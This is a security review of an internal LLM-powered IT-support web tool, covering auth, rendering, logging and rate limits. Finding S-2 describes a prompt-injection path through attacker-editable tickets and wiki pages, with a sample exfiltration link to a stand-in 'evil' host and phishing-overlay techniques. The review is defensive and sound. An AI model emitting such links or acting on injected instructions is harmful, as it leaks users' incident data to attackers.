# Security Review: Architecture Spine (2026-11-07 Web UI update)

- **Reviewer:** fresh-context application-security reviewer
- **Date:** 2026-11-07
- **Scope:** AD-4 (2026-11-07), AD-12 to AD-17, Conventions (Identity, Logging, UI). Checked against the current code in `ui/src/`, `src/itops_agent/api/`, `Dockerfile`, `infra/iam/policy.json`.
- **Context:** internal tool for IT support engineers. Entra sign-in with assignment required. No document-level ACLs. Data is ITSM tickets and SOPs, which can include PII and infrastructure details.

## Verdict

The design is sound. Redirect-only MSAL, a strict `script-src 'self'` CSP, API-side JWT validation with aud/iss/tid/scp/role, a private S3 bucket with OAC, and an internal ALB behind a VPC origin are all the right choices. **I would not block go-live on the design itself.** I would block on four gaps that the spine leaves open:

1. Nothing stops `ITOPS_AUTH_MODE=disabled` from reaching AWS (S-1).
2. Answer HTML and source URLs are not hardened to the level the spine implies (S-2, S-3).
3. Answers stay in `localStorage` after sign-out (S-4).
4. There is no per-user cost or abuse control on an Opus-backed endpoint (S-6).

The code today still uses the retired `X-User-Id` path on both sides. That is expected before implementation, but it is listed (S-0) so it is not missed.

| # | Severity | Title |
|---|---|---|
| S-0 | High (implementation gap) | API and UI still use the trusted `X-User-Id` header |
| S-1 | High | `ITOPS_AUTH_MODE=disabled` can be deployed to AWS |
| S-2 | Medium | DOMPurify defaults are too permissive for LLM- and attacker-influenced markdown |
| S-3 | Medium | Source `url` goes into `href` without a scheme allow-list |
| S-4 | Medium | Answer history in `localStorage` survives sign-out and is shared across users |
| S-5 | Medium | Token validation details: `azp`, `ver`, exact claim matching, required `oid`, JWKS refetch amplification |
| S-6 | Medium | No rate limiting or concurrency cap per user; stream duration is unbounded |
| S-7 | Medium | CloudFront to ALB protocol is not specified (HTTP vs HTTPS) |
| S-8 | Medium | Free-text PII in logs: feedback `comment`, and possibly question text |
| S-9 | Low | FastAPI `/docs`, `/redoc`, `/openapi.json` are open through `/api/*` |
| S-10 | Low | Client-controlled `X-Request-Id` goes straight into logs and responses |
| S-11 | Low | Responses on the `/api/*` behavior get no security headers or `Cache-Control: no-store` |
| S-12 | Low | A 401 followed by `acquireTokenRedirect` can loop forever |
| S-13 | Low | Logout and session lifetime are not specified |
| S-14 | Low | CSP fine-tuning: `style-src 'unsafe-inline'`, Trusted Types, Permissions-Policy |
| S-15 | Low | `/healthz` exposes the version; the ALB has no path allow-list |
| S-16 | Info | Secrets and IAM: no secrets in the design; keep local-only credential settings out of prod |

---

## Findings

### S-0: High (implementation gap). API and UI still use the trusted `X-User-Id` header
- **Location:** `src/itops_agent/api/app.py:39-40` (`current_user` reads `X-User-Id`, defaults to `"anonymous"`), `ui/src/api.ts:4,28,44` (sends `X-User-Id: itops-ui`, no `Authorization`). The module docstring still describes the gateway model.
- **Issue:** if this code were deployed behind AD-15 unchanged, every request would be anonymous and any caller could set any identity. AD-4 and AD-13 retire this path, but nothing checks that it is gone.
- **Fix:**
  - Delete `current_user` and the header from both sides.
  - Add a test that `/v1/ask` and `/v1/feedback` return 401 with no token, even when `X-User-Id` is present.
  - Suggested AD-13 addition: "*`X-User-Id` is never read. A test asserts that a request carrying only `X-User-Id` gets 401.*"

### S-1: High. `ITOPS_AUTH_MODE=disabled` can be deployed to AWS
- **Location:** AD-13 (Settings bullet). `src/itops_agent/api/server.py` binds `0.0.0.0`.
- **Issue:** AD-13 says `disabled` is "for local runs only" and logs a warning. Nothing enforces that. A copied `.env`, a wrong task definition variable, or a debugging change would expose the whole knowledge base to anyone who can reach the CloudFront URL. That URL is public (WAF is deferred), so this means the internet, not only the tenant.
- Locally, `disabled` together with the `0.0.0.0` bind exposes the API to the LAN.
- **Fix (AD-13 text change):** replace the `disabled` sentence with:
  > `disabled` yields `UserContext(user_id="dev", roles=[])` and is honoured only when **all** of these hold: `ITOPS_ENV=local`, the server binds `127.0.0.1`, and no `ECS_CONTAINER_METADATA_URI*` variable is present. Otherwise startup fails. `ApiStack` sets `ITOPS_AUTH_MODE=entra` explicitly, and a CDK assertion test fails synth if any task definition sets `disabled`. `/healthz` never reports the auth mode.
- Also make the local server default to `HOST=127.0.0.1`. Set `0.0.0.0` only in the Dockerfile `CMD` environment.

### S-2: Medium. DOMPurify defaults are too permissive for LLM- and attacker-influenced markdown
- **Location:** `ui/src/format.ts` `renderAnswer`, `ui/src/components/AnswerCard.tsx` (`dangerouslySetInnerHTML`). The spine does not cover answer rendering.
- **Issue:** `answer_markdown` is written by the model from retrieved tickets and wiki pages. Anyone who can file an Ivanti ticket or edit a Confluence page controls that content, so it is attacker-influenced (AD-3 acknowledges this).
  - DOMPurify with default settings removes script execution, so direct XSS that could read the `sessionStorage` tokens is unlikely, especially behind `script-src 'self'`.
  - The defaults still allow `<form>`, `<input>`, `<img>`, `<style>`, `style=` attributes and arbitrary `http(s):`/`mailto:` links. That leaves room for:
    - **UI redress and phishing:** a `<style>` tag or `position:fixed` overlay can fake a "session expired, re-enter password" panel. `form-action 'self'` limits where a form can post, but a link out works fine.
    - **Data exfiltration through links:** an injected instruction makes the model emit `[click for runbook](https://evil/?q=<summary of incident>)`.
    - `<img>` beacons are blocked by `img-src 'self' data:`. That depends on the CSP never being relaxed.
  - The regex that adds `target="_blank"` after sanitising is fragile but safe, because it only adds attributes.
- **Fix:**
  - Sanitise with an explicit profile:
    ```ts
    DOMPurify.sanitize(html, {
      USE_PROFILES: { html: true },
      FORBID_TAGS: ["style", "form", "input", "button", "textarea", "select", "img", "iframe", "svg", "math"],
      FORBID_ATTR: ["style", "class", "id"],
      ALLOWED_URI_REGEXP: /^(https:|mailto:|#)/i,
      ADD_ATTR: ["data-cite"],
    });
    ```
  - Create the citation `<button>` chips **after** sanitising, by walking text nodes or by a DOMPurify `afterSanitizeElements` hook. Then `button` can stay forbidden for model output.
  - Add `target`/`rel` in a DOMPurify `afterSanitizeAttributes` hook instead of the string replace.
  - Optional: show the link host next to every outbound link, or allow links only to hosts that appear in `sources[].doc.url`.
- **AD text:** add a rule to AD-14, or a new AD-18 "Answer rendering":
  > `answer_markdown` is untrusted. It is rendered only by `ui/src/format.ts` through marked + DOMPurify with a fixed allow-list: no style, form, img or iframe; only `https:`/`mailto:` URIs. Citation chips are added after sanitising. No other component uses `dangerouslySetInnerHTML`. A unit test feeds a payload corpus (script, `javascript:` links, style overlays, forms, img beacons) and asserts that the output contains none of them.

### S-3: Medium. Source `url` goes into `href` without a scheme allow-list
- **Location:** `ui/src/components/Details.tsx` `SourceCard`: `<a href={d.url} target="_blank" rel="noreferrer">`.
- **Issue:** `doc.url` comes from the index, which the external pipeline writes from Ivanti, Confluence and SharePoint. React 19 blocks `javascript:` URLs, but it allows `data:`, `vbscript:` (legacy), `file:` and any external `http:` URL. A poisoned or mis-ingested record can link to a phishing page that is labelled as an internal SOP.
- **Fix:**
  - Render the link only when `new URL(d.url).protocol === "https:"` and the host is in an allow-list from `config.json` (for example `sourceHosts: ["<tenant>.ivanticloud.com", "<corp>.atlassian.net", "<corp>.sharepoint.com"]`). Otherwise show plain text.
  - Keep `rel="noopener noreferrer"`.
- **AD text:** extend AD-12's `config.json` keys with `sourceHosts`, and state in the rendering rule that source links are scheme- and host-allow-listed.

### S-4: Medium. Answer history in `localStorage` survives sign-out and is shared across users
- **Location:** `ui/src/App.tsx` (`STORE_KEY = "itops-ui-history"`, up to 30 full `AgentAnswer`s in `localStorage`). AD-12 says tokens go in `sessionStorage` but says nothing about app data.
- **Issue:** each saved answer includes `sources[].doc.body`, which is full ticket text that may contain PII, hostnames or credentials pasted into tickets. It stays on disk with no expiry, survives sign-out and browser restart, and the next person on a shared or jump-box browser profile sees it. This defeats the point of choosing `sessionStorage` for tokens.
- **Fix:**
  - Store history in `sessionStorage`, or keep it in `localStorage` under a key scoped to the user's `oid` that is cleared on logout and on account change.
  - Store only question, `request_id`, status and answer markdown, not `sources[].doc.body` or `trace`.
  - Add a TTL of about 8 hours.
- **AD text (AD-12, Cache bullet):**
  > Cache: `sessionStorage`. App data (ask history) also lives in `sessionStorage` and never includes record bodies. Logout clears it.

### S-5: Medium. Token validation details
- **Location:** AD-13.
- **What is already right:** `algorithms=["RS256"]` is pinned, which prevents alg-confusion and `none`. v1 tokens fail because the `iss` check expects `login.microsoftonline.com/{tid}/v2.0` while v1 uses `sts.windows.net`. App-only tokens fail the `scp` requirement. Leeway of 60 s is fine. Gaps:
  1. **`azp` is not checked.** Any other client app in the tenant that a user or admin consents to `access_as_user` can call the API with a valid token. Assignment required on the API limits who, not which client. Pin `azp` to the SPA client ID, as a list in case a CLI client is added later.
  2. **`ver` is not checked.** Require `ver == "2.0"` explicitly. It costs nothing and documents intent if `iss` handling is ever relaxed for multi-tenant use.
  3. **Claim matching must be exact.** `scp` is a space-delimited string, so use `"access_as_user" in scp.split()` and not a substring match. `roles` is a list, so use exact membership.
  4. **`oid` must be required.** Use PyJWT `options={"require": ["exp","nbf","iat","iss","aud","oid","tid","scp"]}` so a token without `oid` never produces `user_id=None`.
  5. **JWKS refetch amplification.** `PyJWKClient.get_signing_key` refetches the JWKS on every unknown `kid`. Unauthenticated requests with random `kid` values turn each request into an outbound call to Entra, plus threadpool pressure. Construct it with `cache_jwk_set=True, lifespan=3600` and rate-limit unknown-`kid` refreshes to about one per minute, returning 401 in between. Also reject tokens over about 8 KB before parsing.
  6. Guest (B2B) users pass the `tid` check because their tokens carry the resource tenant's `tid`. That is acceptable because assignment is required, but say so in the runbook so the group owners know.
- **AD text (AD-13, second bullet):**
  > It requires RS256 only, `ver` = `2.0`, `aud` = the API client-ID GUID, `iss` = `https://login.microsoftonline.com/{tenant}/v2.0`, `tid` = the configured tenant, `azp` ∈ `ITOPS_AUTH_ALLOWED_CLIENTS` (default: the SPA client ID), a present `oid`, a valid `exp`/`nbf` (60 s leeway), `access_as_user` as an exact element of `scp.split()`, and `ITOps.User` as an exact element of `roles`. The JWKS is cached for 1 h, and unknown-`kid` refreshes are throttled to one per minute.

### S-6: Medium. No rate limiting or concurrency cap per user; stream duration is unbounded
- **Location:** AD-15 and AD-16. WAF is deferred.
- **Issue:** each ask runs several Opus calls, costing dollars and minutes. Nothing limits a script, a looping tab or a stolen token. Heartbeats every 10 s keep a stream alive past CloudFront's 60 s origin timeout, so a hung orchestrator can hold a connection and a threadpool slot for as long as it likes. The threadpool is shared with JWKS fetches.
- **Fix (proportional, no WAF needed):**
  - Limit in-process per `oid`, after auth: at most 2 concurrent asks and about 30 asks per 10 minutes. Return 429 with `Retry-After`.
  - Set a hard server-side ask deadline (for example 180 s). After it, emit `{"type":"error","error":{"code":"timeout"}}` and close.
  - Set ECS service max tasks.
  - Add AWS Budgets and CloudWatch alarms on Bedrock spend and on the `UsageMeter` token totals per `oid`.
  - Keep the body caps: `question` ≤ 8000 already; also cap the client-passed history length.
- **AD text:** add to AD-16:
  > Per-user limits: ≤2 concurrent asks and N/10 min per `oid` (429 + `Retry-After`). There is a server-side ask deadline `ITOPS_ASK_TIMEOUT_S` (default 180). Token usage is logged per `oid`, with a Bedrock budget alarm.
- Move the WAF rate-based rule from "Deferred" to a go-live criterion if the CloudFront URL stays publicly resolvable.

### S-7: Medium. CloudFront to ALB protocol is not specified
- **Location:** AD-15 (Origin bullet). The Structural Seed does not say either.
- **Issue:** bearer tokens and answers cross the CloudFront to ALB hop. VPC origin traffic stays on the AWS network, but many corporate standards ("TLS everywhere", PCI-style controls) will flag HTTP, and the spine is silent on it. CloudFront with an HTTPS VPC origin also validates the ALB certificate against the origin domain name, which needs planning: a public ACM certificate for an internal DNS name, or the custom domain.
- **Fix:** decide now and write it down.
  - Preferred: the ALB has an HTTPS:443 listener with an ACM certificate for `itops-api-internal.<corp-domain>`. The VPC origin uses `HTTPS_ONLY` with TLSv1.2+. The ALB has no HTTP listener.
  - Alternative: if HTTP is chosen for v1, record it as an accepted risk with the reason ("VPC origin traffic is on AWS private network; ALB not reachable from outside the CloudFront service SG").
- **AD text (AD-15):**
  > Origin protocol `HTTPS_ONLY` (TLS 1.2+) to an HTTPS:443 listener with an ACM certificate; the ALB has no plain-HTTP listener. The task security group admits only the ALB security group.

### S-8: Medium. Free-text PII in logs
- **Location:** `src/itops_agent/api/app.py` `feedback` logs `comment=body.comment` raw. The Conventions say "never raw PII". Whether question text is logged is not stated.
- **Issue:** engineers paste alerts, usernames, IPs and sometimes credentials into questions and feedback. CloudWatch retention and access are usually broader than access to the app.
- **Fix:**
  - Run `comment` (and `question`, if logged) through `guardrails/sanitize.py` PII redaction before logging, or log only a length and hash.
  - Set CloudWatch log-group retention explicitly in `ApiStack` (for example 30 to 90 days).
  - Keep `access_log=False`, or make sure any access log never includes the `Authorization` header. FastAPI/uvicorn do not log headers by default.
  - Never log exception reprs from `api/auth.py` that contain the raw token.
- **AD text:** extend the Logging convention:
  > Free text (question, feedback comment) is redacted by `sanitize.py` before logging. Tokens and `Authorization` are never logged, including in auth error paths. Log-group retention is set in CDK.

### S-9: Low. FastAPI docs are open through `/api/*`
- **Location:** `api/app.py` (default `FastAPI(...)`), AD-15.
- **Issue:** `/api/docs`, `/api/redoc` and `/api/openapi.json` are reachable without authentication through CloudFront. They expose the API surface, and Swagger UI loads scripts from a CDN, which the `/api/*` behavior has no CSP against.
- **Fix:** in non-local environments use `FastAPI(docs_url=None, redoc_url=None, openapi_url=None)`, or put the docs behind auth. Add to AD-13: "*Only `/healthz` is unauthenticated; docs endpoints are disabled outside local.*"

### S-10: Low. Client-controlled `X-Request-Id`
- **Location:** `api/app.py` `ask` uses `x_request_id or uuid4`.
- **Issue:** a caller can inject arbitrary strings (log forging, very long values) and can collide with another user's `request_id` to muddy feedback attribution. The convention says `request_id` is UUID4.
- **Fix:** accept the header only if it matches the UUID format, otherwise generate one. Better, always generate it server-side and echo the client value in a separate `client_request_id` field.

### S-11: Low. No security headers or `no-store` on `/api/*` responses
- **Location:** AD-14 attaches the `itops-web` headers policy to the default behavior. AD-15 defines no response headers policy for `/api/*`.
- **Issue:** API responses are personalised and sensitive. Without `Cache-Control: no-store` the browser may cache them on disk. `nosniff` and HSTS are missing on that path.
- **Fix:** attach an `itops-api` response headers policy to `/api/*` with HSTS, `nosniff`, `Cache-Control: no-store` (override origin), and `frame-ancestors 'none'`. Alternatively the API sets `Cache-Control: no-store` itself.

### S-12: Low. Endless 401 to `acquireTokenRedirect` loop
- **Location:** AD-12 (`on a 401 from the API, call acquireTokenRedirect`).
- **Issue:** a persistent 401, for example a misconfigured `aud`, a clock problem or a missing role mapped wrongly to 401, sends the browser into an endless Entra round-trip loop. That makes support harder and can trigger Entra throttling.
- **Fix:** "*On a 401, retry once with `acquireTokenSilent({forceRefresh:true})`, then at most one `acquireTokenRedirect` per session (flag in `sessionStorage`). After that, show an error with the `request_id`. A 403 never triggers a redirect.*"

### S-13: Low. Logout and session lifetime are not specified
- **Location:** AD-12 sets `postLogoutRedirectUri` but there is no logout rule.
- **Issue:** with no visible sign-out, a shared machine keeps the session until the tab closes. SPA refresh tokens last up to 24 h. History (S-4) persists.
- **Fix:**
  - Add a "Sign out" control that calls `logoutRedirect({account, postLogoutRedirectUri})` and clears app storage.
  - Show the signed-in user's name, so they can spot a wrong account.
  - In the runbook, recommend a Conditional Access sign-in frequency (for example 8 to 12 h) and compliant-device or MFA for the SPA app.
- **AD text (AD-12):** add "*Sign-out uses `logoutRedirect` and clears all app storage. Session lifetime is governed by Conditional Access, set in the runbook.*"

### S-14: Low. CSP fine-tuning
- **Location:** AD-14 CSP.
- **Checked against the UI:**
  - The built `index.html` has no inline scripts: Vite emits `/assets/*.js` and `*.css`.
  - The favicon is a `data:` SVG, which `img-src data:` covers.
  - There are no external fonts (system font stack) and no workers.
  - React `style={{...}}` uses CSSOM, which CSP does not block.
  - MSAL needs only `login.microsoftonline.com` for `connect-src`/`frame-src`. Note: if the tenant uses a custom or vanity authority, or `login.windows.net` appears, add it.
  - So the CSP works for the current UI.
- **Gaps:**
  - `style-src 'unsafe-inline'` is not needed by React or Vite in production and widens the impact of S-2 (style attributes in sanitised HTML). Try `style-src 'self'` and keep `'unsafe-inline'` only if a library needs it.
  - Consider `require-trusted-types-for 'script'; trusted-types dompurify default`. DOMPurify supports `RETURN_TRUSTED_TYPE`, and this guarantees the single `dangerouslySetInnerHTML` sink is sanitised.
  - Add `Permissions-Policy: camera=(), microphone=(), geolocation=()` and `upgrade-insecure-requests` (harmless).
  - Add a `report-to`/`report-uri` endpoint, or deploy in `Content-Security-Policy-Report-Only` first in dev.
- **AD text:** change `style-src 'self' 'unsafe-inline'` to `style-src 'self'` (pending a dev check), and add `require-trusted-types-for 'script'`.

### S-15: Low. `/healthz` exposure and ALB path allow-list
- **Location:** AD-13 (`/healthz` stays open), AD-15.
- **Issue:** `/api/healthz` is public through CloudFront and returns `version`. That is minor fingerprinting. The UI polls it every 15 s (`App.tsx`), which adds unauthenticated traffic per open tab. The ALB forwards any path.
- **Fix:**
  - Return `{"status":"ok"}` only, and keep the version in an authenticated `/v1/meta`.
  - Optionally use a separate ALB target-group health-check path that CloudFront does not route.
  - ALB listener rules forward only `/v1/*` and `/healthz`, with a default fixed-response 404.
  - Lengthen the UI poll interval, or poll only while the tab is visible.

### S-16: Info. Secrets and IAM
- No secrets in the design: the Entra flow is a public client with PKCE, the API needs no client secret, and AWS uses the task role. This is confirmed by `.env.example`, `Dockerfile` (copies only `src`, `pyproject`, lock) and `.gitignore` (`.env`).
- `config.py` supports `ITOPS_BEDROCK_API_KEY`, `ITOPS_OPENSEARCH_PASSWORD` and `opensearch_auth=none|basic` for local testing. Fail startup outside `ITOPS_ENV=local` if any of these is set, or if `opensearch_auth != sigv4`, the same pattern as S-1.
- `infra/iam/policy.json` is read-only and well scoped. Narrow `guardrail/*` to the configured guardrail ARN in CDK.
- `config.json` is public by design and contains only public identifiers. Keep it that way: add a test or CDK assertion that it has only the 4 or 5 expected keys.

---

## Go-live checklist (what an internal security review would ask for)

1. S-0 and S-1 fixed, with tests: no anonymous path in AWS.
2. S-2 and S-3: answer and source rendering allow-listed, with a payload test.
3. S-4 and S-13: no ticket bodies persisted after sign-out; sign-out control present.
4. S-5: `azp`/`ver`/exact-claim checks and JWKS throttling.
5. S-6: per-user limits, ask deadline and a Bedrock budget alarm. Otherwise enable the deferred WAF with a rate-based rule.
6. S-7: CloudFront to ALB protocol decided and written down (HTTPS preferred).
7. S-8: feedback and question free text redacted before logging; log retention set.

The Low items can follow in the first hardening iteration.
